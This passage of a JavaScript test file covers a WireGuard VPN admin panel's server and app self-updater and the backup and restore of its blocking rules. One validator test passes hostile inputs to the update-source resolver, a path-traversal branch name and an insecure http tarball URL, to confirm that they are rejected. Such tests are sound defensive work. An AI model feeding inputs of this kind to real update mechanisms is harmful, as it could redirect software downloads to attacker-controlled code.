  while (u.state().job.running) await new Promise((r) => setTimeout(r, 50));
  const done = u.state();
  assert.equal(done.job.ok, true);
  assert.ok(done.job.log.some((l) => /not interrupted/.test(l)));
  assert.equal(done.lastCheck.available, null);
  assert.equal(done.lastCheck.installed, a.available);
  assert.equal(u.updateAvailable(), false);
  assert.deepEqual(events.map((e) => [e.type, e.actor]), [['server.update', 'admin']]);
  assert.match(events[0].msg, /updated from .* to /);
});

test('app self-updater resolves GitHub source, parses commits and runs pull-and-setup job', async () => {
  assert.deepEqual(updates.resolveAppUpdateSource({}), {
    repo: 'thanhsangdrive-netizen/vps_WireGuardUI',
    branch: 'main',
    tarball: 'https://github.com/thanhsangdrive-netizen/vps_WireGuardUI/archive/refs/heads/main.tar.gz',
  });
  assert.equal(
    updates.resolveAppUpdateSource({ updateRepo: 'bad repo!', updateBranch: '../evil', updateTarball: 'http://insecure' }).tarball,
    'https://github.com/thanhsangdrive-netizen/vps_WireGuardUI/archive/refs/heads/main.tar.gz',
  );
  assert.deepEqual(
    updates.parseGithubCommit({ sha: 'a1b2c3d4e5f67890', commit: { message: 'Fix routing\n\nDetails', committer: { date: '2026-12-17T00:00:00Z' } } }),
    { commit: 'a1b2c3d4e5f67890', shortCommit: 'a1b2c3d', message: 'Fix routing', date: '2026-12-17T00:00:00Z' },
  );
  assert.equal(updates.commitsMatch('3e68e96', '3e68e96371978afc'), true);
  assert.equal(updates.commitsMatch('3e68e96', 'f0c4a12987654321'), false);

  const events = [];
  const quiet = { info() {}, warn() {}, error() {} };
  const u = updates.createUpdater({
    config: { mock: true, version: '2.1.0', build: { commit: '3e68e96' }, mockAppLatest: 'f0c4a12987654321' },
    log: quiet,
    onEvent: (type, msg, actor) => events.push({ type, msg, actor }),
  });
  const ac = await u.checkApp();
  assert.equal(ac.available, true);
  assert.equal(ac.shortLatest, 'f0c4a12');
  assert.equal(u.updateAvailable(), true);

  const appJob = u.upgradeApp('admin');
  assert.equal(appJob.running, true);
  assert.equal(u.upgradeApp('admin'), appJob);
  while (u.state().appJob.running) await new Promise((r) => setTimeout(r, 50));
  const st = u.state();
  assert.equal(st.appJob.ok, true);
  assert.ok(st.appJob.log.some((l) => /Running latest installer/.test(l)));
  assert.equal(st.appCheck.available, false);
  assert.equal((await u.versions()).appCommit, 'f0c4a12');
  assert.ok(events.some((e) => e.type === 'server.update' && /f0c4a12/.test(e.msg)));
});

test('backup keeps blocking rules; restoring over existing clients and groups works', async () => {
  const { store, vpn } = await setup();
  const kids = vpn.createGroup({ name: 'Kids' }, 'test');
  const tablet = vpn.createClient({ name: 'Tablet', groupId: kids.id }, 'test');
  store.addBlockRules({ scope: 'all', targetId: 0, action: 'block', items: [{ kind: 'domain', value: 'tiktok.com' }] });
  store.addBlockRules({ scope: 'group', targetId: kids.id, action: 'block', items: [{ kind: 'address', value: 'any:25/tcp' }] });
  store.addBlockRules({ scope: 'client', targetId: tablet.id, action: 'allow', items: [{ kind: 'domain', value: 'tiktok.com' }] });
  const backup = JSON.parse(JSON.stringify(vpn.exportBackup()));
  assert.equal(backup.blocking.length, 3);
  assert.equal(backup.blocking.find((r) => r.scope === 'client').client, tablet.public_key);
  backup.blocking.push({ scope: 'all', kind: 'domain', value: 'not a site!', action: 'block' }, { scope: 'group', group: 'Gone', value: 'x.com', action: 'block' });

  // The target server already has clients, groups and rules of its own
  const other = await setup();
  other.vpn.createGroup({ name: 'Old' }, 'test');
  other.vpn.createClient({ name: 'Old phone' }, 'test');
  other.store.addBlockRules({ scope: 'all', targetId: 0, action: 'block', items: [{ kind: 'domain', value: 'old.example' }] });
  await other.vpn.importBackup(backup, 'test');
  const rules = other.store.listBlockRules().map((r) => [r.scope, r.target_name, r.value, r.action]).sort();
  assert.deepEqual(rules, [
    ['all', null, 'tiktok.com', 'block'],
    ['client', 'Tablet', 'tiktok.com', 'allow'],
    ['group', 'Kids', 'any:25/tcp', 'block'],
  ]);
  assert.deepEqual(other.store.listGroups().map((g) => g.name), ['Kids']);

  // A backup from before blocking existed leaves the rules for everyone alone
  delete backup.blocking;
  await other.vpn.importBackup(backup, 'test');
  assert.deepEqual(other.store.listBlockRules().map((r) => r.value), ['tiktok.com']);
});
